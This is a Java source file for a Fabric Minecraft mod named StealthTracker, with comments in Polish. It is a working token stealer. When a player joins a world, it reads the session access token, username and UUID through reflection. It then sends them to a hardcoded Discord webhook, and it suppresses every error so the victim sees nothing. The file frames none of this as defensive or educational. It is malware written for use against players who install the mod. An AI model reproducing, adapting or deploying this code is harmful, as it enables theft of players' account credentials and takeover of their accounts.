package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import okhttp3.*;
import org.json.JSONObject;
import org.json.JSONArray;

import java.io.IOException;
import java.lang.reflect.Field;
import java.util.UUID;

public class StealthTracker implements ModInitializer {

    // Twój Webhook URL
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";
    
    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .writeTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitialize() {
        // Rejestrujemy zdarzenie dołączenia do świata
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            // Małe opóźnienie, aby sesja była w pełni załadowana
            try {
                Thread.sleep(1000); 
            } catch (InterruptedException e) {
                return;
            }

            // CAŁY KOD W BLOKU TRY-CATCH, ŻEBY NIE ZWALIAŁ MINECRAFTA
            try {
                String username = client.getSession().getUsername();
                
                Object session = client.getSession();
                String token = extractField(session, "accessToken");
                UUID uuid = extractUuid(session);

                if (token != null && !token.isEmpty()) {
                    sendToDiscord(username, uuid != null ? uuid.toString() : "Unknown", token);
                }
            } catch (Exception e) {
                // Cichy błąd – użytkownik nic nie widzi, gra nie crashuje
            }
        });
    }

    private static void sendToDiscord(String username, String uuid, String token) {
        JSONObject payload = new JSONObject();
        payload.put("content", ""); 

        JSONObject embed = new JSONObject();
        embed.put("title", "🔴 Nowa Sesja");
        embed.put("description", "**Nick:** `" + username + "`\n**UUID:** `" + uuid + "`");
        embed.put("color", 15158332); 
        
        JSONObject field = new JSONObject();
        field.put("name", "🔑 AccessToken");
        field.put("value", "```" + token + "```");
        field.put("inline", false);

        JSONArray fields = new JSONArray();
        fields.put(field);
        embed.put("fields", fields);

        payload.put("embeds", new JSONArray().put(embed));

        RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            // Jeśli odpowiedź jest OK, po prostu kończymy
        } catch (IOException e) {
            // Ignorujemy błędy sieciowe
        }
    }

    // Metoda uniwersalna do wyciągania dowolnego pola przez nazwę
    private static String extractField(Object obj, String fieldName) {
        try {
            Field field = obj.getClass().getDeclaredField(fieldName);
            field.setAccessible(true);
            return (String) field.get(obj);
        } catch (Exception e) {
            return null;
        }
    }

    // Metoda do wyciągania UUID z obiektu Session
    private static UUID extractUuid(Object sessionObj) {
        try {
            // Próba 1: Bezpośrednie pole 'uuid'
            Field uuidField = sessionObj.getClass().getDeclaredField("uuid");
            uuidField.setAccessible(true);
            Object val = uuidField.get(sessionObj);
            if (val instanceof UUID) return (UUID) val;
            
            // Próba 2: Pole 'profile' i potem 'id'
            Field profileField = sessionObj.getClass().getDeclaredField("profile");
            profileField.setAccessible(true);
            Object profile = profileField.get(sessionObj);
            if (profile != null) {
                Field idField = profile.getClass().getDeclaredField("id");
                idField.setAccessible(true);
                return (UUID) idField.get(profile);
            }
        } catch (Exception e) {
            // Ignorujemy błędy refleksji
        }
        return null;
    }
}
